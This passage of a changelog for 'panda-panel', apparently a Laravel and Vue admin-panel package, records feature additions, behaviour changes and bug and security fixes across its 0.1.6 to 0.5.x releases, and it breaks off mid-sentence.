# Changelog

All notable changes to `panda-panel` are documented here.

The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and this project
adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Added

- **A searchable `Select` scrolls for more rather than stopping at its first bounded page.**
  `resolveOptions()` accepts a one-indexed `page`, applied as `forPage($page, optionLimit())` on a
  relation, handed to an `optionsUsing()` callback that names `int $page` and/or `int $limit`, and
  sliced from a static list's search-narrowed results. `Select::lastResolveHadMore()` says, right
  after, whether the page just resolved was full — `PanelFormOptionsController` serializes it as
  `hasMore` alongside `options`, and a select itself serializes the same flag for its first page as
  `hasMoreOptions`. The combobox tracks a scroll position per field and asks for the next page on
  reaching the end of what it already has, appending the result rather than replacing the list —
  and, as a safety net for an `optionsUsing()` callback written before pagination existed and so
  ignores both parameters, stops asking once a page adds nothing the list did not already hold,
  rather than appending the same answer forever. See
  [Scroll pagination](docs/forms/fields/select.md#scroll-pagination).

  **Behaviour change:** the frontend contract is now version 4. Run
  `php artisan panel:assets --update` and rebuild — an unpublished frontend degrades rather than
  breaking: it never reads `hasMore`/`hasMoreOptions`, so it never offers "load more" and keeps
  asking for page 1 forever, exactly as it always did.

### Fixed

- **A static-options searchable `Select` ignored its own search term.** `resolveOptions()` had no
  branch for "no relation, no `optionsUsing()`, but `searchable()`" and fell through to the
  relation-less default, which returns the whole `options()` list unconditionally. The combobox
  showed a search box and a spinner, then handed back the exact same unfiltered list whatever was
  typed — a search that visibly ran and silently did nothing. The static branch now narrows the
  list to the labels containing the term, case-insensitively, the same way the relation branch
  already compares (`like '%term%'`). `Select::optionsUsing()` and a `relationship()` select are
  unaffected; both already applied the term to a query.

## [0.5.10] - 2026-11-26

This release was tagged as a patch and carries changes that can need an edit, so
a `^0.5` constraint picks them up on `composer update`. Each is marked below and
written out in
[Breaking changes](docs/upgrading/breaking-changes.md#0510).

### Added

- **Page tours.** A resource (`Resource::tour(string $page)`), a resource page
  (`ResourcePage::tour()`), or a standalone page (`Page::tour()`) may declare a
  few steps of information or tutorial. All three answer `null` by default, and
  a page with no tour draws nothing. A tour opens by itself on a reader's first
  visit and from a button in the page header afterwards; "seen" is kept in the
  browser. Steps point at a field, a column, an action, a shell region, or any
  selector, and are built from the `Popover`, `Dialog`, and `Button` primitives
  the panel already ships. See
  [Page tours](docs/pages-navigation/tours.md).

  **Breaking:** `Resource`, `ResourcePage`, and `Page` now define `tour()`, and
  `ResourcePage` defines `tourMetadata()`. A class of your own that already has
  a method by either name, with a different signature, is a fatal error.

  **Behaviour change:** the frontend contract is now version 3. Run
  `php artisan panel:assets --update` and rebuild.

### Changed

- **Behaviour change:** `MoneyInput`'s rule list carries an
  `ExactFloatAmount` object after `decimal`. It casts to the string
  `exact_float_amount:{decimals}`, so code that compares or stringifies the
  rule list sees one more entry.

### Fixed

- **A `MoneyInput` refuses an over-precise JSON number instead of rounding it.**
  `decimal:0,{n}` reads a float through a string cast that keeps 14 significant
  digits, so `{"amount": 10.000000000000001}` passed validation and was stored
  as `10.00`, while the same amount sent as a string was refused. A float that
  needs more than 15 significant digits, or has more decimals than the
  currency, is now refused with the `decimal` rule's own message. Digits the
  JSON decoder itself drops (`100.00000000000000001` is `100.0`) cannot be
  seen by any rule; send amounts as strings. **Behaviour change:** a `live()`
  hook that sets a raw computed float such as `0.1 + 0.2` into a money field is
  now refused too — set a string at the field's precision.
- **A refused submit keeps the form.** `FormRenderer` visited without saying
  anything about state, so Inertia mounted the page again for every answer —
  including a validation failure. The typed values were gone and no message was
  shown; a dialog simply closed. It now preserves state when the answer carries
  errors, and a successful write starts the next page afresh as before. The
  integrations page had the same fault, and never showed its errors at all.
- **A form no longer submits over something it cannot send.** A date or time
  typed by hand that is not one, and a file still uploading, both leave the
  field's value null, which an optional field accepts — so submitting saved
  "nothing" over what was on screen. The submit is now refused, with a message
  against the field, until the text is corrected or the upload ends.
- **A fresh form from the server replaces what was typed.** `FormRenderer`
  took a new `form`'s schema and kept the old values, errors, and the controls'
  own drafts. **Behaviour change:** an Inertia visit that preserves state and
  brings back a *different* form — an action elsewhere on an edit page that
  changed the record — now replaces unsaved edits. A custom page that renders
  `FormRenderer` must pass a stable object: one rebuilt on every render resets
  the form on every render.
- **An action or relation dialog shows the form that was asked for last.** An
  older request answering second replaced the newer one, including its submit
  URL.
- **The date picker's calendar opens on the date held.** It opened on the
  current month, and where the bounds excluded today that was a grid with
  nothing to choose. An empty field opens on today, moved inside the bounds.

## [0.5.9] - 2026-10-31

### Fixed

- **An aggregate over a camelCase relation no longer renders empty.**
  Eloquent snake-cases the relation when it names an aggregate, so
  `withCount('lineItems')` writes `line_items_count`. The column derived its
  name by only replacing dots, read `lineItems_count`, found nothing, and
  showed every row blank — for `counts()`, `exists()`, `sum()`, `avg()`,
  `min()` and `max()` alike. The name is now derived with Eloquent's rule and
  passed to the query as an explicit `as` alias, so the two cannot disagree.
  Names for single-word relations (`posts_count`) are unchanged.
- **`->counts(...)->sortable()` sorts by the aggregate again.** `sortable()`
  reset the sort column `counts()` had set, so a column not named after the
  generated attribute ordered by a column that is not in the select — an
  error on MySQL and PostgreSQL, a silent no-op on SQLite. The aggregate
  attribute is now the fallback whichever order the two are called in.

## [0.5.8] - 2026-09-28

### Added

- **`MoneyInput`.** An amount typed with the locale's separators and the
  currency's symbol, submitted as a decimal string in both directions, rounded
  on its digits rather than through a float, and optionally stored as an integer
  count of minor units with `storedAsMinorUnits()`. See
  [Money](docs/forms/fields/money.md).
- **`panda-panel.forms.currency`** (`PANDA_PANEL_CURRENCY`, default `USD`): the
  currency a money field uses when it names none.

## [0.5.7] - 2026-09-25

### Changed

- **A `searchable()` select is a combobox.** The trigger reads like any other
  select and opens onto a search box over the list; a multiple one names the
  first three choices and counts the rest. A record found by searching keeps its
  name on the trigger after the popup closes. The panel now publishes a
  `components/ui/combobox` primitive.

## [0.5.6] - 2026-09-24

### Changed

- **The rich text, Markdown, and code fields are real editors.** `RichEditor` is
  Tiptap, `MarkdownEditor` is `md-editor-v3`, and `CodeEditor` is Monaco. The
  stored values are what they were. Nothing is fetched from a CDN at runtime.

  **Breaking:** six npm dependencies are new —
  `@guolao/vue-monaco-editor`, `@tiptap/pm`, `@tiptap/starter-kit`,
  `@tiptap/vue-3`, `md-editor-v3`, and `monaco-editor` — and an application has
  to install them before it can build. The build may need
  `NODE_OPTIONS=--max-old-space-size=4096`.

  **Breaking:** `resources/js/panel/forms/markdown.ts` and its
  `renderMarkdown()` are gone. An import of either no longer resolves.

## [0.5.5] - 2026-09-24

### Changed

- **Date and time fields take typed input.** Each is a text input —
  `YYYY-MM-DD`, `HH:mm`, or `HH:mm:ss` — with a button that opens a calendar or
  an hour, minute, and second picker. A browser test that clicked the old
  trigger to open the control has to click the button beside the input.

## [0.5.4] - 2026-09-15

### Fixed

- **An update no longer overwrites a file it has no record of.** `new` meant
  two different things: a file the application does not have, and a file it
  does have that the manifest has never heard of. The first is safe to write.
  The second is not, and `panel:assets --update` wrote it anyway.

  The flat translation layout is how this reaches an ordinary project.
  Publishing into `lang/{locale}` puts the panel's strings beside the
  application's own, and `formats.php`, `notifications.php` and
  `integrations.php` are names an application is every bit as likely to have
  chosen for itself. Such a file was never published by anybody, so nothing
  recorded it — and the first `--update` after an upgrade wrote the package's
  copy straight over it. One project lost `formats.currency_prefix` that way,
  and every amount on every screen rendered as the name of the key that used
  to hold it. A partial override is destroyed the same way:
  `lang/vendor/panda-panel/{locale}/frontend.php` holding only the keys an
  application added is a complete and supported file, and replacing it with
  ours deletes every key it existed to add.

  A file on disk that the manifest has never heard of and that differs from
  ours is now a **conflict**. From here it cannot be told from an unrecorded
  copy of ours, and guessing is the one thing this mechanism exists not to do.
  `--reconciled=<path>` keeps yours, `--force` takes ours, and until one of
  those is asked for nothing is written. `new` still means what it always
  should have: the file is not there, so there is nothing to lose.

  This also lifts a limitation the docs stated outright. A file published by
  `vendor:publish` and then edited with no `--update` in between had no
  ancestor, read as `new`, and was overwritten on the next release. It is
  protected now.

### Changed

- **`config/panda-panel.php` no longer claims the flat layout overwrites
  nothing.** It said "Nothing is overwritten either way — the merge only ever
  adds to what the package shipped". That is true of the runtime loader and
  was never true of the publisher, which is where the damage happened. The
  comment now says what each half actually does.

## [0.5.3] - 2026-09-15

### Fixed

- **A select filter's options may be keyed by id, and the type now says so.**
  `SelectFilter::options()` declared `array<array-key, string>`'s stricter
  cousin, `array<string, string>` — a shape no caller can actually hand over,
  because PHP coerces a decimal-integer string key straight back to an integer.
  So `->options(Project::query()->pluck('name', 'id')->all())`, which is how
  nearly every id-keyed filter is built, failed static analysis in the
  consuming application, and casting the key to a string to satisfy it did
  nothing at all.

  Nothing about the behaviour changes: the filter was written for id keys
  throughout — `sanitize()` already accepted an `int`, `describe()` exists
  precisely to stop an id-keyed chip reading `Status: 3`, and `extraArray()`
  already sent keys through `strval()`. This was the annotation disagreeing
  with the code, and `SelectFilter` was the only options-taking component in
  the package that had not already been corrected to `array-key`;
  `SelectColumn`, `Select`, `Radio`, `CheckboxList` and `ToggleButtons` all
  said so already.

  Four tests now pin the id-keyed path end to end — filtering, the chip label,
  the serialized option values, and the whitelist — which nothing covered
  before.

## [0.5.2] - 2026-09-15

Two bug fixes, both in the seam between the package and an application that has
published its frontend. Neither needs a source edit in an application.

### Fixed

- **The relation action-form route no longer collides with Wayfinder's form
  variants.** Wayfinder names a generated helper after the last segment of a
  route name, and with `formVariants: true` it declares a second one with
  `Form` appended — so `panel.{id}.relations.action` already owned `actionForm`
  in that module, and `panel.{id}.relations.action-form` redeclared it. Every
  panel's generated routes failed `tsc` with TS2451, three errors per panel,
  and the only workarounds left to an application were turning form variants
  off everywhere or editing generated output. Wayfinder (v0.1.21) has no
  per-route filter or rename, so the name is resolved where it is registered:
  the GET route is now named `action-form-schema`.

  **The URI is unchanged.** `GET {panel}/relations/action-form` and its POST
  twin are exactly where they were, so published components, `RelationEndpoints`
  and anything holding a URL are unaffected. Only the route *name* moved, and
  only that one — see [Breaking changes](docs/upgrading/breaking-changes.md) if
  your application calls `route()` on it.

  `WayfinderRouteNamingTest` now reproduces Wayfinder's naming rule over every
  route this package registers, so a future name that would break a consumer's
  build fails here first.
- **An update no longer turns a file you edited into a stale one.**
  `AssetManifest::write()` hashed the copy on disk for every published file, so
  `panel:assets --update` recorded a locally modified file's own edit as its
  ancestor. The file then read as `out of date` on the next run — the package's
  copy no longer matched an ancestor that was now the edit — and `out of date`
  is the one status an update overwrites without asking. **Every deliberate
  customisation survived exactly one release**, and a `CONFLICT` was quietly
  downgraded to a file safe to throw away.

  The recorded hash is now the ancestor it always claimed to be: the *package*
  version that copy was last brought level with. It moves only for a file the
  run actually reconciled — one overwritten from the package, or one
  `--reconciled` named — so `modified` and `conflict` files keep their
  ancestry however often `--update` runs.

  Two consequences worth knowing about:

  - A file you deleted on purpose stays `deleted by you`. Its record used to be
    dropped, which made it read as `new` on the next run and wrote it straight
    back.
  - A `conflict` is still a `conflict`, and still fails a check that treats one
    as drift. This fix preserves ancestry; it does not suppress conflicts.

  **If you have already lost ancestry to this**, a file that should read as
  `yours` and reads as `out of date` is the symptom. Do not run `--update`
  until you have re-recorded it — see `--reconciled` below.

### Added

- **`panel:assets --reconciled=<path>`** — the supported way out of a conflict
  that keeps both copies. Merge the package's changes into your file by hand,
  then name the file: the ancestor moves to the package's current copy, your
  contents are left exactly as they are, and the file reads as `yours` from
  then on.

  ```bash
  php artisan panel:assets --reconciled=resources/js/panel/tables/DataTable.vue
  ```

  It writes no file, it is repeatable, and it acts only on the paths you name —
  there is deliberately no flag that settles every conflict at once, because
  the state exists to make somebody read a diff. A path this package does not
  publish is refused rather than ignored.

  This replaces two pieces of advice that were wrong. `--force` was documented
  as the way to finish a merge, and it is not: it overwrites your file with the
  package's copy, so a file you merged and then forced has lost the merge. And
  `docs/upgrading/asset-conflicts.md` carried a snippet for writing
  `.panel-assets.json` by hand, because no supported call could record a
  resolution. `AssetManifest::reconcile()` is that call.

## [0.5.1] - 2026-09-10

No entries were recorded for this release. It carries a one-line change to the
date field component.

## [0.5.0] - 2026-09-10

### Added

- **A table can say something before its rows.** `TableSchema::description()`
  is standing context — what the list covers, what it leaves out, how current
  it is — and `callout()` is for what is true today: a locked period, records
  needing attention, a sync that runs every fifteen minutes. Callouts stack,
  and they are the same `Callout` a form section uses rather than a
  table-shaped copy of it, so a warning looks the same wherever the panel
  shows one. Both render in relation managers too.
- **A table's columns are the things it can be filtered by.** A query builder
  that declares no `constraints()` now offers the columns already on screen,
  with the operators each type supports. Declaring `TextColumn::make('email')`
  and `TextConstraint::make('email')` meant keeping two lists in step, and the
  failure was quiet — a column added to one and not the other was a column the
  reader could see and could not filter by. `queryable(false)` opts a column
  out and `queryConstraint()` gives one a comparison its type cannot express.
- **A time is picked from the panel's own controls.** `PanelTimePicker` —
  hour, minute, and seconds only when the field asks for them. The datetime
  field composes it with the calendar.
- **Indonesian is a first-class locale, and stays that way.** Key parity,
  placeholder parity and a structural audit of package-owned copy all run in
  the ordinary suite. See [Localization](docs/configuration/localization.md).

### Changed

- **Time and datetime fields no longer render browser-native controls.**
  `<input type="time">` and `<input type="datetime-local">` are drawn by the
  browser rather than by the panel: three engines draw three different things,
  none themeable, none matching the form around them, and some of them round a
  value carrying seconds to the minute on the first edit.

  **Behaviour change:** the controls look and behave differently. No source
  edit is needed — the value crossing the boundary is unchanged, and the
  validation rules are untouched.
- **A datetime bound is enforced to the minute on the boundary day.** A
  `min` of `2026-09-10 09:30` used to constrain only the calendar once the
  control became a calendar, so `2026-09-10 08:00` was still reachable. Times
  before the bound are now unselectable on that date.

  **Behaviour change:** a time that was previously reachable on a boundary day
  is not. That is the rule the server was already applying.
- **New query-builder conditions follow the visible columns.** Hiding a column
  takes it out of the choices "Add condition" offers, and showing it puts it
  back. A condition already built is left alone — hiding a display column
  changes what you are looking at, not what you asked the table for.

  **Behaviour change:** a table with a query builder and no declared
  `constraints()` used to offer nothing and now offers its columns.
- Touch targets on the switch, the dialog close and the icon-small button meet
  44×44 below the `sm` breakpoint, by growing the target rather than the glyph.

### Fixed

- **A date field's helper and error reach the control that takes focus.**
  `PanelDatePicker` has a wrapper for its clear button to sit against, and
  `aria-describedby` was landing there — described text announced to nobody.
- **The query builder no longer produces a native date input.** Its `:type`
  binding resolved to `date` at runtime from a date constraint's semantic
  metadata, with no literal attribute anywhere for a search to find.
- **Two accessible names were hardcoded English.** The dashboard guide's copy
  button and the colour field's swatch announced English in every language;
  one of them also lower-cased a label, which produces nothing meaningful in a
  language that does not work that way.
- **The Indonesian import error pluralises.** It omitted the `:verb`
  placeholder English uses, so it read "kolom tersebut" whether one column was
  missing or six.
- Editor content is styled by the panel rather than the browser, motion
  respects `prefers-reduced-motion`, and stacked bar charts are scaled to
  their stacks.

## [0.4.1] - 2026-09-10

_No entries were recorded for this tag, and none are owed: it carried three
working documents into `PandaPanel_UIUX_Audit/` and changed no source, no
translation and no test. Reconstructed from the tag rather than written from
memory — `git diff v0.4.0 v0.4.1` is three added Markdown files._

## [0.4.0] - 2026-09-10

### Added

- **A panel's colours can say "good" and "careful" without hard-coding green and amber.**
  `--success` and `--warning` join the semantic tokens, with foreground pairs and `--color-*`
  aliases, and the ten places that reached for a literal Tailwind colour now read them. A panel
  that themes its palette themes these too, in both schemes.
- **A stat can say what its movement *means*, not just which way it went.**
  `higherIsBetter()`, `lowerIsBetter()` and `sentiment(StatSentiment)` state whether a rise is
  welcome. Revenue rising and error rate rising are the same arithmetic and opposite news, and
  until now the widget assumed the first.
- **Editor content is styled by the package rather than by the browser.** The rich and markdown
  editors emitted `prose` classes for a typography plugin this package does not load, so a heading
  inside an editor was whatever the browser's default said. `.panel-prose` styles that content from
  the panel's own tokens, so it follows the theme and the appearance like everything else.
- **Motion respects `prefers-reduced-motion`.** Transitions and animations on package-owned
  surfaces collapse when the reader has asked for that, with loading spinners and skeletons
  deliberately exempt: those communicate that work is still happening, which is the essential-motion
  case rather than decoration.
- **A real-browser verification harness, installing nothing.** `tests/browser` drives Chrome over
  the DevTools Protocol from Node's own WebSocket client — no new dependency, no lockfile change,
  and `npm run ci` is untouched. It exists because focus rings, target sizes and resolved styles are
  answers only a layout engine gives, and source review kept having to guess at them.

### Changed

- **A stats trend with no declared meaning now renders neutral.** `trend()` used to set the arrow
  and the colour from one argument, on the assumption that up is good — so an error rate rising
  was drawn in green. Direction now drives the arrow and the wording; meaning drives the colour.

  **Breaking:** every existing `trend()` call still compiles and still renders, and its colour
  becomes neutral. A dashboard that used green and red to carry meaning stops carrying it until the
  metric says which way is good. One method per stat restores it —
  `higherIsBetter()` is exactly what the old behaviour assumed. See
  [Breaking changes](docs/upgrading/breaking-changes.md).
- **Controls meet a 44×44 touch target below the `sm` breakpoint.** The switch, the dialog close
  and the icon-small button were between 16 and 32 CSS pixels of hit area on a phone. They grow
  their target rather than their glyph, so nothing looks different on a desktop.

### Fixed

- **A panel's custom theme applies in dark mode, and reaches the overlays.** Three faults
  compounded: the palette was resolved as "light, always", so a themed panel kept its light colours
  in the dark; the resolved appearance was read from `matchMedia` rather than from reactive state,
  so on `system` the stylesheet followed the operating system and everything computed from it did
  not; and the palette was written to the shell, which every dialog, sheet, popover, select,
  dropdown, tooltip and toast is teleported out of. The palette now follows the resolved appearance
  and is written to the document element, so a portal inherits it. `PanelTheme` also gained
  `sidebar-background`, the name the sidebar utilities actually resolve — `sidebar` set a variable
  nothing read, and is still accepted.
- **Several token pairs no longer put low-contrast text on their own background.** The corrected
  ones are measured rather than eyeballed: the test parses the real stylesheet and computes the
  ratios, so a future edit that regresses one fails here.
- **Every form field is described by its own label, helper and error.** Fields generated ids from a
  state path, so two entries of a repeater rendered the same `id` — a duplicate in the document,
  and a label that pointed at whichever came first. Identity is now derived once and separated into
  a DOM id and a state path, and a repeater entry carries its own scope. The state path is
  unchanged, so `live()` and validation keys are unaffected.
- **A repeater keeps each entry's identity when the list changes.** Collapsed state and item labels
  were keyed by array index, so removing the first entry moved every collapse and every label onto
  its neighbour. They follow the entry now. Removing an entry also leaves focus on a surviving one
  rather than on nothing.
- **A rejected submit moves focus to the first field that was rejected.** The error summary said
  what was wrong and left the reader to find it, which on a long form is a scroll and a guess.
- **Tabs, the appearance control and the password toggle work from the keyboard.** All three were
  clickable and none was reachable in the way its role promised.
- **The email verification countdown restarts when a code is resent.** It counted from mount, so a
  second code left a timer describing the first.
- **Header navigation exposes the destinations underneath a parent.** A group with children was a
  button that went to the first of them, so the rest were unreachable from the header.
- **Search is a combobox, and says what happened.** It was a text input beside a list of results
  with nothing tying them together, and a request that failed looked exactly like a search that
  matched nothing. Failure, emptiness, staleness and loading are now distinct — in the panel's
  search and in a remote select.
- **A table's rows line up with its header.** Selection checkboxes, the search row, group summaries
  and the footer each counted the leading and trailing columns for themselves, so a table with row
  selection *and* actions drew the footer one cell out. One computation now feeds all five.
- **Sort direction is exposed, and rows can be reordered from the keyboard.** Reordering was a drag
  handle and nothing else, which is a pointer-only feature; the same control is now also a menu.
- **A chart's categories map to the right points.** A zero-based index was read against a one-based
  value, so every label sat one place to the left, the first hit area was drawn off the left edge,
  and the last category had no target at all — its data was on screen and unreachable by pointer or
  keyboard. The chart also carries a textual equivalent of its data, and its series are told apart
  by dash pattern as well as by colour.
- **A stacked bar chart is scaled to its stacks.** Stacking worked; the axis did not know about it.
  Two series of 60 and 120 make a column 180 tall, and the axis stopped at 120 — so the upper
  segment was placed above the plot and drawn over whatever was there. Negative stacks failed from
  the other end, each segment landing one full segment too low. The axis and the rectangles now
  read the same running total.
- **A repeater inside a repeater validates all the way down.** `schema()` takes any form component
  and a repeater is one, but rule generation stopped one level in: a `required()` on a nested field
  was accepted, rendered, serialized and never enforced. Dehydration always recursed, so nothing was
  ever mass-assigned — the data was right and the guarantee was missing. Depth is not a parameter:
  each level asks its children the same question.

  **Behaviour change:** a nested entry that was incomplete used to save and now fails validation,
  which is what the schema always said should happen. Only forms that actually nest a repeater are
  affected, and only where a rule was being missed. See
  [Breaking changes](docs/upgrading/breaking-changes.md).
- **The rich editor shows where focus is and which formats are on.** Its toolbar buttons reported no
  pressed state, and the editing surface itself drew no focus indicator.
- **The panel's own interface text is translatable.** Twenty-two strings were English literals in
  components, and one control built its accessible name by lower-casing a label — which produces
  nothing meaningful in a language that does not work that way.

#### A note on the accessibility work above

Semantics, focus behaviour, resolved styles and target sizes are asserted against Chrome. Other
engines are not covered, and announcement quality by a screen reader is not verified — no claim
here rests on one.

## [0.3.0] - 2026-09-09

### Security

- **A relation group can decide who may write it.** `FormSchema::saveRelations()` wrote every
  `Relationship` group a form declared, so the form's own permission was the permission for all of
  them. Embedding a salary in an employee form is a layout decision; who may write it is not — and
  the group did not even have to be rendered, because a crafted body carrying `salary[amount]` was
  enough. `Relationship::authorize()` answers per group, on the server, asked once per write. A
  refusal reaches the validation rules as well as the writer, so somebody who may not supply a
  value is not blocked by it being required. Groups without it behave exactly as before.
- **A field can refuse writes, not just look like it does.** `disabled()` is presentation and is
  documented as such: the browser does not submit a disabled control, and a request the browser
  never made can carry anything. Guarding a field therefore took two declarations, and forgetting
  the second left a form that looked locked over a column that was open. `immutable()` and
  `immutableOn()` say both at once — rendered disabled, never dehydrated, and not required on the
  pages where they apply. `disabled()` and `dehydrated(false)` are unchanged.
- **Notification channels can tell two tenants apart.** The channel was named after a row id, which
  is unique inside one database; an application with a database per tenant has a user 1 in each of
  them and broadcasting is one shared namespace, so they shared a private channel. A panel using
  this package's tenancy is now isolated without configuration, a central context gets a namespace
  of its own rather than falling back to the bare id, and `Panel::broadcastChannelUsing()` covers
  tenancy this package cannot see. Producer, subscriber and `NotificationChannel::authorize()` read
  one resolver, and the channel is captured when a notification is created so a queued broadcast
  keeps the tenant that sent it. A panel without tenancy keeps the name it had.
- **An action that declared modal copy waits to be confirmed.** `modalHeading()` and
  `modalDescription()` were accepted, serialized, and then ignored: the handler ran on the first
  click and neither sentence was shown. Destructive actions were written believing that guard was
  there. Every entry point — resource, relation, bulk, infolist — now shares one predicate.

### Added

- `live()` works on every surface that renders a form: create, edit, an action's form, a relation
  form, and a relation action's form, through one context and one endpoint. `visible()` and
  `hidden()` can read the form state, so a rebuild can change which fields exist.
- `FormState`, `Get` and `Set` for reactive callbacks, with an explicit state patch so a server can
  clear a child field that its parent has invalidated. Callbacks asking for none of them are called
  exactly as before.
- `Select::optionsUsing()` and `Select::modifyOptionsQueryUsing()` receive the form state, so a
  searchable select can be scoped by a sibling field.
- `Panel::brandName()` accepts a closure, and `Panel::tenantLabel()` names the current tenant —
  both evaluated per render, and tenant identity is shown whether or not there is a switcher.
- `ResourcePage::$submitLabel`, duplicate state-path detection, and a frontend/backend contract
  version that reports drift with the command that fixes it.

### Fixed

- **A `Select` bound to a cast enum no longer loses the value.** The form cast tested for string
  and int, and an enum case is neither, so it read as null: the control came up blank, the browser
  posted the blank back, and an edit meant to change some other field wrote null over it. Backed
  enums are unwrapped to their backing value — an int-backed enum stays an int on the wire.
- **Clearing a persisted filter clears it.** A query string cannot spell an empty array, so an
  explicit clear is sent as `filters=`, and `ConvertEmptyStringsToNull` rewrote that to null before
  the table read it — making "I cleared everything" indistinguishable from "I said nothing", which
  with persistence on means the opposite. Presence of the key is now what is asked, so all three
  states are distinct. Persisted column overrides shared the reader and the fix.
- **"Add condition" works on a table that filters immediately.** A rule with no value yet is not a
  condition and the server rightly refused it — but its answer then replaced the editor, deleting
  the row the user had just added. The editor keeps what is still being written and sends only what
  can run; the sanitizer is unchanged.
- Relation manager actions can carry forms, on rows, in bulk, and in the header — including file
  uploads, validation, and dehydration — without an application controller or routes.
- `recordTitle()` falls back to the record key instead of assuming a `name` attribute.

## [0.1.9] - 2026-08-29

_No entries were recorded for this tag. It was cut on 2026-08-29 from a commit that
descends from `v0.2.0` (2026-08-21), so `v0.1.9` contains everything `v0.2.0` does while
sorting below it. See [Versioning policy](docs/upgrading/versioning.md)._

## [0.2.0] - 2026-08-21

### Added

- **Published translations stop being frozen at the release they were published from.** An
  application reaches for `vendor:publish --tag=panda-panel-translations` for one reason — to reword
  a sentence the package chose — and until now that reword was permanent in both directions: its
  copy of `lang/vendor/panda-panel` won forever, so every string the package improved afterwards
  stopped at the vendor directory with nothing to say so. The tag existed; the way back did not.

  They are tracked in `.panel-assets.json` alongside the frontend now, and the same three-way
  comparison applies: `panel:assets` reports a published file the package has since changed,
  `--update` writes back the ones this application never touched, `--force` takes the rest, and a
  file edited on both sides is reported as a `CONFLICT` and never resolved by guessing. A locale a
  later release adds lands in the same directory as `new`.

  Tracked only once the choice has been made — `PublishedAssets::files()` includes a translation
  from the moment `lang/vendor/panda-panel` exists and never before it. An application that
  published nothing is not told about files it did not ask for, and cannot fall behind in the first
  place: it reads the package's own `lang/`, which is also why publishing to *add* a locale is the
  one thing not to do. That directory is consulted whether or not anything was published into it.

  `panel:assets --update` now writes the manifest even when it wrote no files, which is the other
  half of this. `vendor:publish` cannot write `.panel-assets.json`, so a file published and then
  edited with no record in between has no common ancestor — indistinguishable from one a later
  release added, and overwritten by the next update. Publish, run `--update` to record what you
  got, then reword. The command also stops telling you to run `npm run build` after a run that only
  wrote PHP.

  Two things this uncovered. `PublishedAssets::map()` and `translations()` are now the single
  source for both publish tags rather than the provider spelling the lang path out itself, and the
  archive listing in the packaging guide was missing `lang/` and `package.json` — the second is
  read at runtime from inside `vendor/`, and `vitest.config.ts` is export-ignored alongside the
  rest of the toolchain now that the list has been checked.

### Fixed

- **Pinned columns work, and no longer take the table down with them.** Four faults, all in the
  browser half of freezing, and each one alone was enough to make `frozen()` read as broken.

  **The table threw at setup.** `useFrozenColumns` watches the frozen set, Vue evaluates a watch
  source once to discover what it depends on, and that evaluation read `hasActionsColumn` — a
  `const` declared further down `DataTable.vue`. A `ReferenceError` in the temporal dead zone,
  before a single row was drawn. The two computed values now precede the frozen set, and a test
  asserts the order rather than the symptom.

  **Measuring looped back into the render that measured.** `measure(key)` returned a fresh closure
  per render, which Vue treats as a new template ref and re-invokes on every patch — including the
  patch the last invocation caused — and every invocation assigned a new widths object whether or
  not a width had changed. Vue's "Maximum recursive updates exceeded", with nothing in the stack
  naming the table. The ref callback is now stable per column key, does nothing when handed the
  element it already holds, writes only when a width moved by at least half a pixel, measures in a
  `requestAnimationFrame` rather than inside the ref callback, and cancels that frame on teardown.

  **A pinned cell was see-through.** `bg-inherit` can only inherit what the row has, and the rows
  had nothing — the summary footer was explicitly `bg-transparent` — so the scrolling columns
  passed straight under the pinned ones. `TableRow` now defaults to an opaque `bg-background`, so
  any table drawn with these primitives starts opaque, and the panel's own body rows add an opaque
  hover on top of it, and `.panel-table-frozen-cell::before` paints a plate under the inherited colour for rows
  that are legitimately tinted, such as a group band. The seam's own rules moved off
  `[style*='right']` — which a column that declared a `width()` could defeat — onto
  `panel-table-frozen-edge-start` / `-end` classes the renderer writes. All of it lives in the
  published `panda-panel.css`, which the package build imports, so the shipped stylesheet is the
  one that carries it.

  **Pinning switched itself off on a phone for the wrong reason.** The guard summed the frozen
  columns on *both* edges and compared the total to the visible width, so a pinned actions column
  at the trailing edge unpinned the two identity columns at the leading edge — the columns that
  make a narrow table readable at all. The sides are now evaluated separately, against the table's
  scroll lane rather than the container around it, at 85% per side: a side that has all but
  swallowed the lane still lets go, and it lets go alone. The lane is resolved through the same
  `$el` unwrapping the cell refs use, because a ref that holds a *component* yields an undefined
  `clientWidth` and a threshold that can never trigger. On a 360×800 viewport two identity columns
  stay `position: sticky` through a horizontal scroll.

  `resources/js/panel/tables/useFrozenColumns.test.ts` covers the arithmetic and the two
  anti-regressions — a stable ref callback per key, and no state write for identical widths.
  `npm run test:browser` drives a local Chrome at 360×800 against a fixture built from the real
  component and the real stylesheet; it installs nothing, is not part of `npm run ci`, and is not a
  browser test runner. See [Frozen and pinned columns](docs/tables/pinned-columns.md).

## [0.1.8] - 2026-08-19

_No entries were recorded for this tag._

## [0.1.7] - 2026-08-19

_No entries were recorded for this tag._

## [0.1.6] - 2026-08-19

### Added

- **A reader can choose the language, and numbers and dates follow it.** The first three phases
  made the panel translatable; this one makes it switchable, and fixes the half that stayed
  English however the locale was set.

  Name the languages and a switcher appears in the panel header and on the login screen:

  ```php
  // config/panda-panel.php
  'locales' => ['en' => 'English', 'id' => 'Bahasa Indonesia'],
  ```

  Empty by default, and empty means no switcher — an application that serves one language should
  not grow a language menu in every panel header because it upgraded, and one locale is the same
  as none. This decides only the switcher: a panel already follows `app()->getLocale()` however
  that was set. `Panel::locales()` narrows it for a panel serving a different audience. Names are
  written in their own language, because somebody looking for their language is looking for the
  word they would use for it.

  The choice lives in the session, not in a column on your `users` table: a package that required
  a migration to render a dropdown is asking for a schema change to draw a menu. `SetPanelLocale`
  runs directly after `ResolvePanel` in both route groups — before every controller, because a
  schema is built with its labels already resolved. There are two routes rather than one, because
  a login screen is exactly where somebody notices they are reading the wrong language and cannot
  sign in to reach the other one. Both check the submitted code against the panel's own list:
  `app()->setLocale()` accepts any string, and an unchecked one would let a request write a
  directory traversal into the session for the translator to try to load.

  **`number_format($value, 2, '.', ',')` was English in every panel.** Grouping is the one place a
  half-translated interface is not merely awkward — `1,234.56` shown to a reader for whom that
  means one and a bit is a number misread without anybody noticing. A new
  `lang/{locale}/formats.php` holds the separators and the default date patterns, and
  `PandaPanel\Support\Format` is what `Summarizer`, `NumberColumn`, `Stat`, `DateColumn`,
  `DateTimeColumn`, `DateTimeEntry` and the date filter's chips all go through. `DateColumn` gained
  a `defaultFormat()` seam so `DateTimeColumn` can ask for a different pattern; a column that calls
  `->format()` is never touched.

  Deliberately **not** `Illuminate\Support\Number`, which would do this properly through ICU and
